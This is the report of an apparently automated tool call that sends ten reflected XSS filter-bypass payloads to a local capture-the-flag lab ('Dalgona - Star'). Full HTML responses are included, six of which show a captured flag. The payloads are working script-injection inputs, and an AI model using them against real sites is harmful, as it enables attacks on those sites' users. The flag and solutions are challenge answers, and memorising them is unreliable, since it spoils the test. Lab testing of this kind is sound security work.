# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: alert_setter_bypass_round3
- **Call ID**: 3EQrwrqAyGE9Cyisw0l2jTNXucL

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32815
concurrent: 5
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 8192
method: GET
paths: |-
    /page?name=<body/onpageshow=alert("XSS")>
    /page?name=<marquee/onstart=alert("XSS")>
    /page?name=<details/open/ontoggle=alert("XSS")>
    /page?name=<svg/onload=alert("XSS")>
    /page?name=<body/onpageshow=window.alert.call(null,"XSS")>
    /page?name=<body/onpageshow=(function(a){a("XSS")})(alert)>
    /page?name=<body/onpageshow=delete%20window.alert;alert("XSS")>
    /page?name=<body/onpageshow=top.alert("XSS")>
    /page?name=<body/onpageshow=self["alert"]("XSS")>
    /page?name=<body/onpageshow=Function("alert(\"XSS\")")()>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/10] /page?name=<svg/onload=alert("XSS")> -> Status: 200, Size: 811 bytes
[info] [1/10] /page?name=<body/onpageshow=alert("XSS")> -> Status: 200, Size: 983 bytes
[info] [6/10] /page?name=<body/onpageshow=(function(a){a("XSS")})(alert)> -> Status: 200, Size: 1001 bytes
[info] [8/10] /page?name=<body/onpageshow=top.alert("XSS")> -> Status: 200, Size: 987 bytes
[info] [9/10] /page?name=<body/onpageshow=self["alert"]("XSS")> -> Status: 200, Size: 991 bytes
[info] [10/10] /page?name=<body/onpageshow=Function("alert(\"XSS\")")()> -> Status: 200, Size: 999 bytes
[info] [2/10] /page?name=<marquee/onstart=alert("XSS")> -> Status: 200, Size: 1016 bytes
[info] [3/10] /page?name=<details/open/ontoggle=alert("XSS")> -> Status: 200, Size: 1022 bytes
[info] [5/10] /page?name=<body/onpageshow=window.alert.call(null,"XSS")> -> Status: 200, Size: 1000 bytes
[info] [7/10] /page?name=<body/onpageshow=delete%20window.alert;alert("XSS")> -> Status: 200, Size: 1036 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'alert' in response
[info] Request #6: Found keyword 'alert' in response
[info] Request #8: Found keyword 'alert' in response
[info] Request #9: Found keyword 'alert' in response
[info] Request #10: Found keyword 'alert' in response
[info] Request #2: Found keyword 'alert' in response
[info] Request #2: Found keyword 'alert' in response
[info] Request #3: Found keyword 'alert' in response
[info] Request #3: Found keyword 'alert' in response
[info] Request #5: Found keyword 'alert' in response
[info] Request #7: Found keyword 'alert' in response
[info] Request #7: Found keyword 'alert' in response
[info] Request #7: Found keyword 'alert' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3931389689.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /page?name=<svg/onload=alert("XSS")>
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:56 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=<body/onpageshow=alert("XSS")>
Status: 200
Size: 983 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:56 GMT
Content-Length: 983


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=alert("XSS")>>
                                                                                                           ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #6 ---
Path: /page?name=<body/onpageshow=(function(a){a("XSS")})(alert)>
Status: 200
Size: 1001 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:56 GMT
Content-Length: 1001


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=(function(a){a("XSS")})(alert)>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=(function(a){a("XSS")})(alert)>>
                                                                                                                                   ^~~~~~ 
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #8 ---
Path: /page?name=<body/onpageshow=top.alert("XSS")>
Status: 200
Size: 987 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:57 GMT
Content-Length: 987


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=top.alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=top.alert("XSS")>>
                                                                                                               ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #9 ---
Path: /page?name=<body/onpageshow=self["alert"]("XSS")>
Status: 200
Size: 991 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:57 GMT
Content-Length: 991


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=self["alert"]("XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=self["alert"]("XSS")>>
                                                                                                                 ^~~~~~         
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #10 ---
Path: /page?name=<body/onpageshow=Function("alert(\"XSS\")")()>
Status: 200
Size: 999 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:57 GMT
Content-Length: 999


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=Function("alert(\"XSS\")")()>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=Function("alert(\"XSS\")")()>>
                                                                                                                     ^~~~~~             
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #2 ---
Path: /page?name=<marquee/onstart=alert("XSS")>
Status: 200
Size: 1016 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:58 GMT
Content-Length: 1016


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <marquee/onstart=alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                             ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > <marquee/onstart=alert("XSS")>>
  25 |                 </form>
  26 |             </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <marquee/onstart=alert("XSS")>>
                                                                                                           ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #3 ---
Path: /page?name=<details/open/ontoggle=alert("XSS")>
Status: 200
Size: 1022 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:58 GMT
Content-Length: 1022


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <details/open/ontoggle=alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                             ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > <details/open/ontoggle=alert("XSS")>>
  25 |                 </form>
  26 |             </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <details/open/ontoggle=alert("XSS")>>
                                                                                                                 ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #5 ---
Path: /page?name=<body/onpageshow=window.alert.call(null,"XSS")>
Status: 200
Size: 1000 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:58 GMT
Content-Length: 1000


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=window.alert.call(null,"XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=window.alert.call(null,"XSS")>>
                                                                                                                  ^~~~~~                 
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #7 ---
Path: /page?name=<body/onpageshow=delete%20window.alert;alert("XSS")>
Status: 200
Size: 1036 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:18:01 GMT
Content-Length: 1036


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=delete window.alert;alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                             ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=delete window.alert;alert("XSS")>>
  25 |                 </form>
  26 |             </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=delete window.alert;alert("XSS")>>
                                                                                                                         ^~~~~~             
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=delete window.alert;alert("XSS")>>
                                                                                                                               ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /page?name=<svg/onload=alert("XSS")>               200      811       
[info] 1      /page?name=<body/onpageshow=alert("XSS")>          200      983       
[info] 6      /page?name=<body/onpageshow=(function(a){a("X...   200      1001      
[info] 8      /page?name=<body/onpageshow=top.alert("XSS")>      200      987       
[info] 9      /page?name=<body/onpageshow=self["alert"]("XS...   200      991       
[info] 10     /page?name=<body/onpageshow=Function("alert(\...   200      999       
[info] 2      /page?name=<marquee/onstart=alert("XSS")>          200      1016      
[info] 3      /page?name=<details/open/ontoggle=alert("XSS")>    200      1022      
[info] 5      /page?name=<body/onpageshow=window.alert.call...   200      1000      
[info] 7      /page?name=<body/onpageshow=delete%20window.a...   200      1036      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
